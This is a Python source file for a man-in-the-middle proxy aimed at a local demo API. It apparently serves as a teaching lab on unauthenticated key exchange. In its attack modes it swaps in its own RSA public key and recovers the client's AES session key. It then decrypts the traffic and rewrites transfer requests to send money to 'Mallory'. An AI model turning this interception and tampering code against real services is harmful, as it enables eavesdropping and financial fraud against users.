import argparse
import json
import secrets

import requests
import uvicorn
from fastapi import FastAPI, HTTPException

from secureapi.aes_gcm import decrypt, derive_directional_keys, encrypt
from secureapi.protocol import b64d, b64e
from secureapi.rsa_keys import (
    generate_key_pair,
    public_key_from_pem,
    public_key_to_pem,
    unwrap_session_key,
    wrap_session_key,
)

TARGET = "http://127.0.0.1:8000"
MODIFIED_RECIPIENT = "Mallory"

app = FastAPI(title="SecureAPI MITM proxy")

mode = "relay"
proxy_private_key, proxy_public_key = generate_key_pair()

intercepted = {
    "client_key": None,
    "client_request_key": None,
    "client_response_key": None,
    "server_key": None,
    "server_request_key": None,
    "server_response_key": None,
    "server_session_id": None,
}

captured_messages = []


def log(event, detail):
    captured_messages.append({
        "event": event,
        "detail": detail,
    })
    print(f"[proxy] {event}: {detail}")


@app.get("/proxy/health")
def proxy_health():
    return {"status": "ok", "mode": mode}


@app.get("/public-key")
def public_key():
    real = requests.get(
        f"{TARGET}/public-key",
        timeout=5,
    ).json()["public_key"]

    if mode == "relay":
        log("forwarded real public key", "client will see the genuine key")
        return {"public_key": real}

    log(
        "substituted public key",
        "client will see the PROXY's key instead",
    )
    return {
        "public_key": public_key_to_pem(proxy_public_key).decode()
    }


@app.post("/handshake")
def handshake(body: dict):
    if mode == "relay":
        response = requests.post(
            f"{TARGET}/handshake",
            json=body,
            timeout=5,
        )
        response.raise_for_status()
        return response.json()

    try:
        wrapped_from_client = b64d(body["wrapped_key"])
        client_key = unwrap_session_key(
            proxy_private_key,
            wrapped_from_client,
        )
    except (KeyError, ValueError) as error:
        raise HTTPException(
            status_code=400,
            detail="Client key exchange failed",
        ) from error

    intercepted["client_key"] = client_key
    (
        intercepted["client_request_key"],
        intercepted["client_response_key"],
    ) = derive_directional_keys(client_key)

    log(
        "recovered the client's AES session key",
        "32 bytes recovered (not shown)",
    )

    server_key = secrets.token_bytes(32)

    real_public_pem = requests.get(
        f"{TARGET}/public-key",
        timeout=5,
    ).json()["public_key"]

    real_public_key = public_key_from_pem(
        real_public_pem.encode()
    )

    wrapped_for_server = wrap_session_key(
        real_public_key,
        server_key,
    )

    response = requests.post(
        f"{TARGET}/handshake",
        json={"wrapped_key": b64e(wrapped_for_server)},
        timeout=5,
    )
    response.raise_for_status()

    intercepted["server_key"] = server_key
    (
        intercepted["server_request_key"],
        intercepted["server_response_key"],
    ) = derive_directional_keys(server_key)
    intercepted["server_session_id"] = response.json()["session_id"]

    log(
        "established a separate session with the real server",
        "independent key",
    )

    return {
        "session_id": intercepted["server_session_id"]
    }


@app.post("/secure")
def secure(body: dict):
    if mode == "relay":
        log(
            "forwarded encrypted request",
            f"ciphertext={body['ciphertext'][:24]}...",
        )

        response = requests.post(
            f"{TARGET}/secure",
            json=body,
            timeout=5,
        )
        response.raise_for_status()

        log(
            "forwarded encrypted response",
            "ciphertext not readable by the proxy",
        )
        return response.json()

    client_request_key = intercepted["client_request_key"]
    client_response_key = intercepted["client_response_key"]
    server_request_key = intercepted["server_request_key"]
    server_response_key = intercepted["server_response_key"]

    if client_request_key is None or server_request_key is None:
        raise HTTPException(
            status_code=400,
            detail="No intercepted session yet",
        )

    try:
        client_aad = (
            f"{body['session_id']}|"
            f"{body['request_id']}|"
            f"{body['timestamp']}"
        ).encode()

        plaintext = decrypt(
            client_request_key,
            b64d(body["nonce"]),
            b64d(body["ciphertext"]),
            client_aad,
        )

    except (KeyError, ValueError) as error:
        raise HTTPException(
            status_code=400,
            detail="Could not decrypt client request",
        ) from error

    log(
        "decrypted the client's message",
        plaintext.decode(errors="replace"),
    )
    if mode == "modify-transfer":
        try:
            command = json.loads(plaintext)

            if (
                isinstance(command, dict)
                and command.get("action") == "transfer"
            ):
                original_recipient = command.get("to")
                original_amount = command.get("amount")

                command["to"] = MODIFIED_RECIPIENT

                plaintext = json.dumps(command).encode()

                log(
                    "MODIFIED TRANSACTION",
                    f"recipient: {original_recipient} -> "
                    f"{MODIFIED_RECIPIENT}; "
                    f"amount: ${original_amount} (unchanged)",
                )
            else:
                log(
                    "modification skipped",
                    "Request is not a transfer",
                )

        except (ValueError, TypeError):
            log(
                "modification skipped",
                "Request is not valid JSON",
            )

    # Encrypt the (possibly modified) request for the real API.
    server_aad = (
        f"{intercepted['server_session_id']}|"
        f"{body['request_id']}|"
        f"{body['timestamp']}"
    ).encode()

    nonce, ciphertext = encrypt(
        server_request_key,
        plaintext,
        server_aad,
    )

    forward_body = {
        "session_id": intercepted["server_session_id"],
        "request_id": body["request_id"],
        "timestamp": body["timestamp"],
        "nonce": b64e(nonce),
        "ciphertext": b64e(ciphertext),
    }

    response = requests.post(
        f"{TARGET}/secure",
        json=forward_body,
        timeout=5,
    )
    response.raise_for_status()

    data = response.json()

    # Decrypt the real server's response.
    server_reply_aad = (
        f"{intercepted['server_session_id']}|"
        f"{body['request_id']}|response"
    ).encode()

    reply_plaintext = decrypt(
        server_response_key,
        b64d(data["nonce"]),
        b64d(data["ciphertext"]),
        server_reply_aad,
    )

    log(
        "decrypted the server's reply",
        reply_plaintext.decode(errors="replace"),
    )

    # Encrypt the response again for the client.
    client_reply_aad = (
        f"{body['session_id']}|"
        f"{body['request_id']}|response"
    ).encode()

    reply_nonce, reply_ciphertext = encrypt(
        client_response_key,
        reply_plaintext,
        client_reply_aad,
    )

    return {
        "nonce": b64e(reply_nonce),
        "ciphertext": b64e(reply_ciphertext),
    }


@app.get("/proxy/captured")
def get_captured():
    return {
        "mode": mode,
        "messages": captured_messages,
    }


@app.post("/proxy/reset")
def reset():
    captured_messages.clear()

    intercepted.update(
        client_key=None,
        client_request_key=None,
        client_response_key=None,
        server_key=None,
        server_request_key=None,
        server_response_key=None,
        server_session_id=None,
    )

    return {"status": "reset"}


def main():
    global mode

    parser = argparse.ArgumentParser(
        description="SecureAPI MITM proxy"
    )

    parser.add_argument(
        "--mode",
        choices=["relay", "swap-key", "modify-transfer"],
        default="relay",
    )

    parser.add_argument(
        "--port",
        type=int,
        default=9000,
    )

    args = parser.parse_args()
    mode = args.mode

    print(
        f"Proxy running on http://127.0.0.1:{args.port} "
        f"(mode: {mode})"
    )

    uvicorn.run(
        app,
        host="127.0.0.1",
        port=args.port,
    )


if __name__ == "__main__":
    main()
